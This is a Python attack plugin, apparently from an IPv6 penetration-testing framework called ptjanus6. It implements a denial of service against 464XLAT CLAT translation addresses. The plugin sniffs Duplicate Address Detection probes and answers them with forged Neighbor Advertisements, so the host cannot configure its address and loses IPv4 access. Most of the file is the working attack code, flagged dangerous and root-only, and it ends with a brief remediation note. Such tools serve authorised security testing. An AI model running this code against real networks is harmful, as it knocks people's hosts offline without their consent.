"""CLAT translation-address DAD denial (survey 4, RFC 6877 Sec 6.3).

Root cause: a 464XLAT CLAT that has no dedicated /64 does NAT44 and then claims a single
IPv6 translation address on the link via ND, defended by Duplicate Address Detection
(RFC 6877 Sec 6.3). DAD trusts any answer (RFC 4862), so an attacker that answers the
CLAT's DAD probe for that one address makes the CLAT believe it is already in use - the
CLAT cannot bring up its translation address, and the host loses IPv4-as-a-Service
entirely while its native IPv6 keeps working (a subtle, IPv4-only outage).

Reactive: the engine sniffs, we answer DAD solicitations - optionally only the one for
the CLAT's address - with a defending Neighbor Advertisement.
"""
from __future__ import annotations

from scapy.layers.inet6 import ICMPv6ND_NA, ICMPv6ND_NS, ICMPv6NDOptDstLLAddr, IPv6
from scapy.layers.l2 import Ether

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption


class CLATDadDenial(AttackPlugin):
    id = "xlat464-clat-dad-dos"
    name = "464XLAT CLAT translation-address DAD denial"
    category = "xlat464"
    aliases = ("clat-dad-dos", "clat-dad")
    description = (
        "Answer the DAD probe for a 464XLAT CLAT's single translation address so the CLAT "
        "cannot configure it - the host loses IPv4aaS while native IPv6 keeps working."
    )
    survey_ref = "4"
    rfc_refs = ("RFC 6877 Sec 6.3", "RFC 4862 Sec 5.4", "RFC 3756 Sec 4.2")
    efficacy = (
        "Local link only, and IPv4aaS-only impact: denies the CLAT's single translation address "
        "via DAD (RFC 6877 Sec 6.3) where DAD is honoured and unprotected; native IPv6 keeps "
        "working."
    )
    severity = "high"
    reactive = True
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("clat-addr", "only deny DAD for this CLAT address (default: any DAD)",
                         default=None),
        ]

    def sniff_filter(self, ctx: AttackContext) -> str:
        return "icmp6 and ip6[40] == 135"

    def _is_dad(self, trigger) -> bool:
        return (trigger is not None and trigger.haslayer(ICMPv6ND_NS)
                and trigger.haslayer(IPv6) and trigger[IPv6].src == "::")

    def respond(self, ctx: AttackContext, trigger) -> list:
        if not self._is_dad(trigger):
            return []
        target = trigger[ICMPv6ND_NS].tgt
        only = ctx.opt("clat-addr")
        if only and target != only:
            return []
        eth = wire.ether_for(wire.ALL_NODES, ctx.src_mac)
        na = ICMPv6ND_NA(tgt=target, R=0, S=0, O=1)  # override, to all-nodes (RFC 4862 5.4.4)
        return [eth / IPv6(src=target, dst=wire.ALL_NODES, hlim=255)
                / na / ICMPv6NDOptDstLLAddr(lladdr=ctx.src_mac)]

    def synthetic_trigger(self, ctx: AttackContext):
        tgt = ctx.opt("clat-addr") or "2001:db8:c1a7::1"
        return (Ether(src="02:00:00:00:00:aa", dst=wire.ipv6_multicast_mac("ff02::1:ff00:1"))
                / IPv6(src="::", dst="ff02::1:ff00:1", hlim=255) / ICMPv6ND_NS(tgt=tgt))

    def remediation(self) -> str:
        return (
            "Enable SAVI/ND inspection and DAD validation on the switch so one port cannot "
            "answer the CLAT's DAD; monitor for IPv4aaS loss coincident with NA storms."
        )
